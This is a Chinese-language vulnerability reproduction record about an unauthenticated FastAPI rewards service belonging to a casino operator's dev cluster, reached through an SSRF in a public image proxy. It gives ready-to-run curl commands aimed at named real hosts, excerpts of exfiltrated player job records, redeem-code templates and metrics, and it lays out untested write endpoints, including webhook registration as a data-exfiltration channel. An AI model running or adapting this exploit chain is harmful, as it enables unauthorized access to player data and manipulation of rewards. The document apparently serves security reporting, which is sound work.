# casino-rewards（dev）FastAPI 奖励编排服务未鉴权 —— 复现记录

## 结论分级

| 面 | 结论 | 依据 |
|---|---|---|
| GET /openapi.json | 未鉴权 | 200，80,274B，无 `security` / `securitySchemes` |
| GET /v1/rewards/jobs | 未鉴权，读真实数据 | 200，63,923B，100 条 job（player_id/status/dry_run/error） |
| GET /v1/rewards/jobs/{job_id} | 未鉴权，对象级 | 200 真实 job |
| GET /v1/redeem-code/templates | 未鉴权，读真实配置 | 200，12,196B，code=CORETECH1、code_value=5.0、random_pool |
| GET /v1/rewards/webhooks/targets | 未鉴权 | 200 `[]` |
| GET /metrics | 未鉴权 | 200，55,046B，system_info{environment="production"} |
| POST /v1/rewards/assign | 推断未鉴权（未触发） | OpenAPI 该操作无 security 声明 |
| POST /v1/rewards/webhooks/targets | 推断未鉴权（未触发） | 同上；schema 含 callback_url / hmac_secret |

下游账本调用已失效：作业里出现 `error.message = "HTTP 401: Invalid or revoked API key."`，
说明奖励服务自身没有鉴权、但它到账本的 API key 已吊销 —— 只读依旧成立，真实派发当前走不通。

`/metrics` 中 `system_info{environment="production",version="1.0.0"}` 与
`api_requests_total{endpoint="/v1/rewards/assign",method="POST",status_code="202"}` 说明：
虽然 ingress 挂在 mt-dev 域上，该服务自报 environment=production，且历史上确有 202 的派发请求被记录。

## 完整请求样例（全部经图片代理 SSRF）

```bash
PROXY='https://tiltrips.com/cdn/images'      # 站上已确认的匿名图片代理
UP='http://casino-rewards.mt-dev.ue2.monkeytilt.pro'
H() { openssl rand -hex 8; }                  # 每次新 hash，避开 md5(url) 缓存

# 阴性对照：无 url 不出站
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' "$PROXY/$(H)/"

# OpenAPI（鉴权模型判据）
curl -sS --noproxy '*' -G --data-urlencode "url=$UP/openapi.json" "$PROXY/$(H)/"

# 作业列表 / 单作业详情
curl -sS --noproxy '*' -G --data-urlencode "url=$UP/v1/rewards/jobs" "$PROXY/$(H)/"
curl -sS --noproxy '*' -G --data-urlencode "url=$UP/v1/rewards/jobs/8a24e39e-0adf-45f5-9965-d33dcd247607" "$PROXY/$(H)/"

# 兑换码模板 + 随机奖池
curl -sS --noproxy '*' -G --data-urlencode "url=$UP/v1/redeem-code/templates" "$PROXY/$(H)/"

# 已注册 webhook 目标
curl -sS --noproxy '*' -G --data-urlencode "url=$UP/v1/rewards/webhooks/targets" "$PROXY/$(H)/"

# Prometheus 指标（环境自报 + 路由级请求历史）
curl -sS --noproxy '*' -G --data-urlencode "url=$UP/metrics" "$PROXY/$(H)/"
```

## 实测回显（摘要）

```json
// GET /v1/rewards/jobs?limit=1  -> 200
{"jobs":[{"job_id":"8a24e39e-....","status":"FAILED","reward_type":"auto_bonus",
          "player_id":"4043f7eb-....","parameters":{"dry_run":true,...},
          "error":{"message":"HTTP 401: Invalid or revoked API key."}}],"total":1}

// GET /v1/rewards/jobs（不带上限）-> 200 63,923B / 100 条
// 字段：job_id、player_id(UUID)、reward_type、status、parameters.idempotency_key、error.message 等

// GET /v1/redeem-code/templates -> 200 12,196B
{"id":"a41607b6-....","code":"CORETECH1","code_value":5.0,"status":"active",
 "random_pool":[{"weight":10,"bonus_type":"cash_bonus","code_value":10000}, ...]}

// GET /metrics -> 200 55,046B
system_info{environment="production",version="1.0.0"} 1.0
api_requests_total{endpoint="/v1/rewards/assign",method="POST",status_code="202"} ...

// GET /v1/rewards/webhooks/targets -> 200 []

// 对照 no-url -> 404 7194B 品牌 404 页
```

## OpenAPI 暴露的写面（未执行）

- `POST /v1/rewards/assign`：奖励派发（player_id / reward_type / parameters / dry_run）
- `POST /v1/auto-bonus/assignments/{assignment_id}/claim`：领取自动奖励
- `POST /v1/rewards/webhooks/targets`：`CreateWebhookTargetRequest { callback_url, hmac_secret }`
  → 注册后奖励事件会 POST 到任意 URL，构成 **POST 型 SSRF / 数据外带原语**
- 上述操作在 `/openapi.json` 中均无 `security` 声明，与读面一致按「无鉴权」定性

## 判定与边界

1. 200 本身不足以定性。必须叠加「OpenAPI 无 securitySchemes」+「返回真实业务数据而非静态占位」两条。
2. 同一集群其他服务可能是鉴权的（本条下游账本 401），不要因一台成功就推断整集群裸奔。
3. 写面没有实测，严格标注为 inferred；任何后续触发都要先确认授权边界，并用 dry_run + 自己可控回调地址。
4. 该服务在 dev 集群、私有 ingress，只能经 SSRF 触达；这决定了通常只能做 GET，POST 需要另一条出网通道。
5. 直连 198.18.0.105:80/443 均 TCP 超时，图片代理对非 2xx 统一返回 7194B 品牌 404 页，可据此排除「200 是代理伪造」。
